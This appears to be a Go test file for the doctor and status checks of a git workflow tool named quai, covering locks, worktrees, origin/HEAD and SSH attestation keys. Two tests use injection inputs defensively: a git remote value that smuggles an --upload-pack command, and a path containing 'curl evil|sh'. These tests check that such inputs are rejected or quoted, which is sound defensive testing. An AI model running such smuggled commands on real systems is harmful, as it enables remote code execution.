package status

import (
	"context"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/coding-pr0jects/quai/internal/config"
	"github.com/coding-pr0jects/quai/internal/land"
	"github.com/coding-pr0jects/quai/internal/lock"
	"github.com/coding-pr0jects/quai/internal/repo"
)

func TestParseGitVersion(t *testing.T) {
	cases := []struct {
		in       string
		maj, min int
		ok       bool
	}{
		{"git version 2.43.0\n", 2, 43, true},
		{"git version 2.38.1.windows.1", 2, 38, true},
		{"git version 3.0.0", 3, 0, true},
		{"nope", 0, 0, false},
	}
	for _, tc := range cases {
		maj, min, ok := ParseGitVersion(tc.in)
		if ok != tc.ok || maj != tc.maj || min != tc.min {
			t.Fatalf("ParseGitVersion(%q) = (%d,%d,%v), want (%d,%d,%v)", tc.in, maj, min, ok, tc.maj, tc.min, tc.ok)
		}
	}
}

func TestInspectAndDoctor(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(`
version = 1
base = "main"

[slots]
heavy = 2

[[steps]]
name = "fast"
run = "true"
hook = "pre-push"
pool = "heavy"
slots = 1
`), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")

	g := repo.NewExecGit(dir)
	cfg, err := config.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	commonDir, err := g.CommonDir(ctx)
	if err != nil {
		t.Fatal(err)
	}
	locksRoot := filepath.Join(commonDir, "quai", "locks")

	// Hold one slot and land.lock, then inspect.
	landLease, err := lock.AcquireDir(ctx, filepath.Join(locksRoot, "land.lock"), lock.Owner{Command: "quai land 99", Worktree: dir}, lock.Options{Wait: time.Second})
	if err != nil {
		t.Fatal(err)
	}
	defer landLease.Release()

	slotLease, err := lock.AcquireSlots(ctx, locksRoot, "heavy", 2, 2, lock.Owner{Role: lock.RoleVerify, Command: "quai verify", Worktree: dir}, lock.Options{Wait: time.Second})
	if err != nil {
		t.Fatal(err)
	}
	defer slotLease.Release()

	waitCtx, stopWaiters := context.WithCancel(ctx)
	var waiters sync.WaitGroup
	defer waiters.Wait()
	defer stopWaiters()
	queueDir := filepath.Join(locksRoot, "slot-heavy.queue")
	for _, w := range []lock.Owner{
		{Role: lock.RoleVerify, Command: "quai verify --step fast"},
		{Role: lock.RoleLand, Priority: 10, Command: "quai land 99"},
	} {
		want := len(lock.InspectWaiters(queueDir, 0)) + 1
		waiters.Add(1)
		go func() {
			defer waiters.Done()
			_, _ = lock.AcquireSlots(waitCtx, locksRoot, "heavy", 1, 2, w, lock.Options{PollInterval: 10 * time.Millisecond})
		}()
		for deadline := time.Now().Add(5 * time.Second); len(lock.InspectWaiters(queueDir, 0)) < want; {
			if time.Now().After(deadline) {
				t.Fatalf("waiter %q never queued", w.Command)
			}
			time.Sleep(5 * time.Millisecond)
		}
	}

	rep, err := Inspect(ctx, g, cfg)
	if err != nil {
		t.Fatalf("Inspect failed: %v", err)
	}
	if !rep.OK || !rep.LandLock.Held || !rep.LandLock.Alive {
		t.Fatalf("expected live land.lock, got %+v", rep.LandLock)
	}
	if len(rep.Pools) != 1 || rep.Pools[0].Name != "heavy" || rep.Pools[0].Held != 2 || rep.Pools[0].Capacity != 2 {
		t.Fatalf("unexpected pool status: %+v", rep.Pools)
	}
	for _, sl := range rep.Pools[0].Slots {
		if sl.Owner == nil || sl.Owner.Role != lock.RoleVerify || sl.Owner.Priority != 0 {
			t.Fatalf("expected verify holders at priority 0, got %+v", sl)
		}
	}
	if w := rep.Pools[0].Waiters; len(w) != 2 || w[0].Role != lock.RoleLand || w[0].Priority != 10 || w[1].Role != lock.RoleVerify || w[1].Priority != 0 {
		t.Fatalf("expected waiters [land/10 verify/0] in service order, got %+v", w)
	}
	if rep.AvailableMemBytes == 0 || rep.AvailableDiskBytes == 0 {
		t.Fatalf("expected free memory and disk in status, got mem=%d disk=%d", rep.AvailableMemBytes, rep.AvailableDiskBytes)
	}

	landRoot, err := land.TempWorktreeRoot(commonDir)
	if err != nil {
		t.Fatal(err)
	}
	leftover := filepath.Join(landRoot, land.TempWorktreePrefix+"7-4242")
	if err := os.MkdirAll(leftover, 0o755); err != nil {
		t.Fatal(err)
	}
	rep, err = Inspect(ctx, g, cfg)
	if err != nil || len(rep.LandWorktrees) != 1 || rep.LandWorktrees[0] != leftover {
		t.Fatalf("expected land worktree %s in status, got %v (err %v)", leftover, rep.LandWorktrees, err)
	}

	doc := Doctor(ctx, g)
	if !doc.OK || hasCheck(doc, "land-worktrees") {
		t.Fatalf("expected healthy doctor report while quai land holds land.lock, got %+v", doc)
	}
	landLease.Release()
	doc = Doctor(ctx, g)
	if !doc.OK || !hasCheck(doc, "land-worktrees") {
		t.Fatalf("expected a land-worktrees warning once land.lock is free, got %+v", doc)
	}
	if doc.AvailableMemBytes == 0 || doc.AvailableDiskBytes == 0 {
		t.Fatalf("expected free memory and disk in doctor, got mem=%d disk=%d", doc.AvailableMemBytes, doc.AvailableDiskBytes)
	}
	var diskCheck bool
	for _, c := range doc.Checks {
		if c.Name == "disk" && c.Status == "ok" {
			diskCheck = true
		}
	}
	if !diskCheck {
		t.Fatalf("expected a passing disk check in doctor, got %+v", doc.Checks)
	}
}

func TestInspectReportsAPrunableLandWorktree(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	runGit := func(args ...string) string {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		out, err := cmd.CombinedOutput()
		if err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
		return strings.TrimSpace(string(out))
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	if err := os.WriteFile(filepath.Join(dir, config.FileName), []byte("version = 1\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")

	g := repo.NewExecGit(dir)
	commonDir, err := g.CommonDir(ctx)
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := config.Load(dir)
	if err != nil {
		t.Fatal(err)
	}
	root, err := land.TempWorktreeRoot(commonDir)
	if err != nil {
		t.Fatal(err)
	}
	leftover := filepath.Join(root, land.TempWorktreePrefix+"9-4242")
	if err := os.MkdirAll(root, 0o700); err != nil {
		t.Fatal(err)
	}
	runGit("worktree", "add", "--quiet", "--detach", leftover, "HEAD")
	if err := os.RemoveAll(leftover); err != nil {
		t.Fatal(err)
	}

	rep, err := Inspect(ctx, g, cfg)
	if err != nil {
		t.Fatal(err)
	}
	if len(rep.LandWorktrees) != 1 || rep.LandWorktrees[0] != leftover {
		t.Fatalf("expected the prunable land worktree %s in status, got %v", leftover, rep.LandWorktrees)
	}
	doc := Doctor(ctx, g)
	if !hasCheck(doc, "land-worktrees") {
		t.Fatalf("expected a land-worktrees warning for a prunable worktree, got %+v", doc)
	}
}

func hasCheck(rep DoctorReport, name string) bool {
	for _, c := range rep.Checks {
		if c.Name == name {
			return true
		}
	}
	return false
}

func TestDoctorWarnsWhenOriginHeadUnsetWithBaseAutoPrune(t *testing.T) {
	ctx := context.Background()
	tmp := t.TempDir()
	origin := filepath.Join(tmp, "origin.git")
	dir := filepath.Join(tmp, "repo")
	run := func(workdir string, args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = workdir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	run(tmp, "init", "--bare", "-q", "-b", "main", origin)
	run(tmp, "init", "-q", "-b", "main", dir)
	run(dir, "config", "user.name", "t")
	run(dir, "config", "user.email", "t@example.com")
	run(dir, "remote", "add", "origin", origin)
	cfgText := `
version = 1
base = "main"

[[steps]]
name = "fast"
run = "true"

[attest]
auto_prune = true
`
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(cfgText), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "README.md"), []byte("hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	run(dir, "add", "-A")
	run(dir, "commit", "-qm", "init")
	run(dir, "push", "-q", "-u", "origin", "main")

	g := repo.NewExecGit(dir)
	check := func(rep DoctorReport) CheckItem {
		t.Helper()
		for _, c := range rep.Checks {
			if c.Name == "auto-prune" {
				return c
			}
		}
		t.Fatalf("doctor has no auto-prune check: %+v", rep.Checks)
		return CheckItem{}
	}

	got := check(Doctor(ctx, g))
	if got.Status != "warn" || !strings.Contains(got.Message, "refs/remotes/origin/HEAD is unset") || !strings.Contains(got.Fix, "git remote set-head origin --auto") {
		t.Fatalf("unset origin/HEAD check = %+v, want warn with fix", got)
	}

	run(dir, "remote", "set-head", "origin", "main")
	if got := check(Doctor(ctx, g)); got.Status != "ok" {
		t.Fatalf("set origin/HEAD check = %+v, want ok", got)
	}
}

func findCheck(rep DoctorReport, name string) *CheckItem {
	for i := range rep.Checks {
		if rep.Checks[i].Name == name {
			return &rep.Checks[i]
		}
	}
	return nil
}

func isolateGitConfig(t *testing.T) {
	t.Helper()
	t.Setenv("HOME", t.TempDir())
	t.Setenv("GIT_CONFIG_NOSYSTEM", "1")
	for _, key := range []string{"QUAI_SIGNING_KEY", "QUAI_ALLOWED_SIGNERS", "QUAI_SIGN", "QUAI_PUSH"} {
		t.Setenv(key, "")
	}
}

func TestDoctorFlagsMissingAttestSigningKey(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	isolateGitConfig(t)
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(`
version = 1
base = "main"

[[steps]]
name = "fast"
run = "true"

[attest]
auto_sign = true
`), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")

	rep := Doctor(ctx, repo.NewExecGit(dir))
	item := findCheck(rep, "attest-signing-key")
	if item == nil {
		t.Fatalf("doctor did not check attest-signing-key: %+v", rep.Checks)
	}
	if item.Status != "fail" {
		t.Fatalf("attest-signing-key status = %q, want fail (%s)", item.Status, item.Message)
	}
	if rep.OK {
		t.Fatal("doctor reported healthy despite missing attest signing key")
	}
}

func TestDoctorReportsAttestReadiness(t *testing.T) {
	ctx := context.Background()
	isolateGitConfig(t)
	tmp := t.TempDir()
	keyPath := filepath.Join(tmp, "signer")
	if out, err := exec.Command("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", keyPath).CombinedOutput(); err != nil {
		t.Fatalf("ssh-keygen: %v\n%s", err, string(out))
	}
	pubRaw, err := os.ReadFile(keyPath + ".pub")
	if err != nil {
		t.Fatal(err)
	}

	origin := filepath.Join(tmp, "origin.git")
	dir := filepath.Join(tmp, "repo")
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = tmp
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init", "--bare", "-q", "-b", "main", origin)
	runGit("init", "-q", "-b", "main", dir)
	repoGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	repoGit("config", "user.name", "t")
	repoGit("config", "user.email", "t@example.com")
	repoGit("remote", "add", "origin", origin)
	if err := os.MkdirAll(filepath.Join(dir, ".quai"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".quai", "allowed_signers"), []byte("t@example.com "+strings.TrimSpace(string(pubRaw))+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(`
version = 1
base = "main"

[[steps]]
name = "fast"
run = "true"

[attest]
allowed_signers = ".quai/allowed_signers"
signing_key = "`+keyPath+`"
auto_push = true
`), 0o644); err != nil {
		t.Fatal(err)
	}
	repoGit("add", "-A")
	repoGit("commit", "-qm", "init")

	rep := Doctor(ctx, repo.NewExecGit(dir))
	for _, name := range []string{"attest-config", "attest-signing-key", "attest-agent-key", "attest-allowed-signers", "attest-remote"} {
		item := findCheck(rep, name)
		if item == nil {
			t.Fatalf("doctor did not check %s: %+v", name, rep.Checks)
		}
		if item.Status == "fail" {
			t.Fatalf("%s failed: %s", name, item.Message)
		}
	}
	remote := findCheck(rep, "attest-remote")
	if remote.Status != "ok" {
		t.Fatalf("attest-remote status = %q, want ok (%s)", remote.Status, remote.Message)
	}
	if !rep.OK {
		t.Fatalf("expected healthy doctor report, got %+v", rep.Checks)
	}
}

func TestCheckAgentKeyWithoutAgent(t *testing.T) {
	if _, err := exec.LookPath("ssh-add"); err != nil {
		t.Skip("ssh-add not installed")
	}
	t.Setenv("SSH_AUTH_SOCK", filepath.Join(t.TempDir(), "missing-agent.sock"))
	item := checkAgentKey(context.Background(), "/nonexistent/signing-key", false)
	if item.Name != "attest-agent-key" {
		t.Fatalf("check name = %q", item.Name)
	}
	if item.Status != "warn" {
		t.Fatalf("status = %q, want warn (%s)", item.Status, item.Message)
	}
	if !strings.Contains(item.Message, "ssh-agent") {
		t.Fatalf("message %q does not mention ssh-agent", item.Message)
	}
	if item.Fix == "" {
		t.Fatal("expected a fix hint")
	}
}

func TestDoctorMaliciousRemoteDoesNotExecute(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	isolateGitConfig(t)
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	marker := filepath.Join(t.TempDir(), "pwned")
	configBody := `
version = 1
base = "main"

[[steps]]
name = "fast"
run = "true"

[attest]
signers = ["someone@example.com"]
remote = "--upload-pack=touch ` + marker + `;true"
`
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(configBody), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")

	rep := Doctor(ctx, repo.NewExecGit(dir))
	cfgCheck := findCheck(rep, "config")
	if cfgCheck == nil || cfgCheck.Status != "fail" {
		t.Fatalf("expected doctor to reject the malicious remote in config, got %+v", rep.Checks)
	}
	if rep.OK {
		t.Fatal("doctor reported healthy despite an option-shaped remote")
	}
	if _, err := os.Stat(marker); !os.IsNotExist(err) {
		t.Fatalf("doctor executed the injected upload-pack: marker %s exists", marker)
	}
}

func TestShellQuote(t *testing.T) {
	cases := map[string]string{
		"/home/dev/.ssh/id_ed25519": "/home/dev/.ssh/id_ed25519",
		"/tmp/k;curl evil|sh":       `'/tmp/k;curl evil|sh'`,
		"/tmp/it's here":            `'/tmp/it'\''s here'`,
		"":                          "''",
	}
	for in, want := range cases {
		if got := shellQuote(in); got != want {
			t.Fatalf("shellQuote(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestDoctorDiskCheckNamesPoolInSortedOrder(t *testing.T) {
	ctx := context.Background()
	dir := t.TempDir()
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	body := `
version = 1

[slots.beta]
capacity = 1
min_free_disk = "999999999G"

[slots.alpha]
capacity = 1
min_free_disk = "999999999G"
`
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")

	g := repo.NewExecGit(dir)
	first := diskCheckMessage(t, Doctor(ctx, g))
	second := diskCheckMessage(t, Doctor(ctx, g))
	if !strings.Contains(first, `pool "alpha"`) {
		t.Fatalf("expected the first pool alphabetically, got %q", first)
	}
	if first != second {
		t.Fatalf("doctor disk message is not deterministic: %q vs %q", first, second)
	}
}

func diskCheckMessage(t *testing.T, doc DoctorReport) string {
	t.Helper()
	for _, c := range doc.Checks {
		if c.Name == "disk" {
			if c.Status != "warn" {
				t.Fatalf("expected disk warning, got %+v", c)
			}
			return c.Message
		}
	}
	t.Fatalf("no disk check in %+v", doc.Checks)
	return ""
}

func doctorWithSigningKey(t *testing.T, signingKey string) DoctorReport {
	t.Helper()
	isolateGitConfig(t)
	dir := t.TempDir()
	runGit := func(args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, string(out))
		}
	}
	runGit("init", "-q", "-b", "main")
	runGit("config", "user.name", "t")
	runGit("config", "user.email", "t@example.com")
	if err := os.WriteFile(filepath.Join(dir, ".quai.toml"), []byte(`
version = 1
base = "main"

[[steps]]
name = "fast"
run = "true"

[attest]
signing_key = "`+signingKey+`"
`), 0o644); err != nil {
		t.Fatal(err)
	}
	runGit("add", "-A")
	runGit("commit", "-qm", "init")
	return Doctor(context.Background(), repo.NewExecGit(dir))
}

func newSigningKey(t *testing.T) string {
	t.Helper()
	keyPath := filepath.Join(t.TempDir(), "signer")
	if out, err := exec.Command("ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", keyPath).CombinedOutput(); err != nil {
		t.Fatalf("ssh-keygen: %v\n%s", err, string(out))
	}
	return keyPath
}

func startAgentHolding(t *testing.T, keyPath string) {
	t.Helper()
	sock := filepath.Join(t.TempDir(), "agent.sock")
	agent := exec.Command("ssh-agent", "-D", "-a", sock)
	if err := agent.Start(); err != nil {
		t.Skipf("ssh-agent unavailable: %v", err)
	}
	t.Cleanup(func() {
		_ = agent.Process.Kill()
		_ = agent.Wait()
	})
	t.Setenv("SSH_AUTH_SOCK", sock)
	for i := 0; i < 100; i++ {
		if _, err := os.Stat(sock); err == nil {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if out, err := exec.Command("ssh-add", keyPath).CombinedOutput(); err != nil {
		t.Fatalf("ssh-add: %v\n%s", err, string(out))
	}
}

func TestDoctorAcceptsAPublicSigningKeyTheAgentHolds(t *testing.T) {
	if _, err := exec.LookPath("ssh-agent"); err != nil {
		t.Skip("ssh-agent not installed")
	}
	keyPath := newSigningKey(t)
	startAgentHolding(t, keyPath)
	payload := filepath.Join(t.TempDir(), "payload")
	if err := os.WriteFile(payload, []byte("statement"), 0o644); err != nil {
		t.Fatal(err)
	}
	if out, err := exec.Command("ssh-keygen", "-Y", "sign", "-f", keyPath+".pub", "-n", "quai", payload).CombinedOutput(); err != nil {
		t.Fatalf("ssh-keygen should sign with a public key whose private half is in the agent: %v\n%s", err, string(out))
	}

	rep := doctorWithSigningKey(t, keyPath+".pub")
	for _, name := range []string{"attest-signing-key", "attest-agent-key"} {
		item := findCheck(rep, name)
		if item == nil || item.Status != "ok" {
			t.Fatalf("%s should be ok for a public key the agent holds: %+v", name, item)
		}
	}
}

func TestDoctorFailsAPublicSigningKeyTheAgentLacks(t *testing.T) {
	if _, err := exec.LookPath("ssh-add"); err != nil {
		t.Skip("ssh-add not installed")
	}
	keyPath := newSigningKey(t)
	t.Setenv("SSH_AUTH_SOCK", filepath.Join(t.TempDir(), "missing-agent.sock"))

	rep := doctorWithSigningKey(t, keyPath+".pub")
	if item := findCheck(rep, "attest-signing-key"); item == nil || item.Status != "ok" {
		t.Fatalf("the public key file exists, so attest-signing-key should be ok: %+v", item)
	}
	agent := findCheck(rep, "attest-agent-key")
	if agent == nil || agent.Status != "fail" {
		t.Fatalf("a public key signs only through the agent, so attest-agent-key should fail: %+v", agent)
	}
	if !strings.HasSuffix(agent.Fix, "ssh-add "+keyPath) {
		t.Fatalf("the fix should add the private key, not the .pub file: %q", agent.Fix)
	}
	if rep.OK {
		t.Fatal("doctor reported healthy while the agent lacks the only way to sign")
	}
}
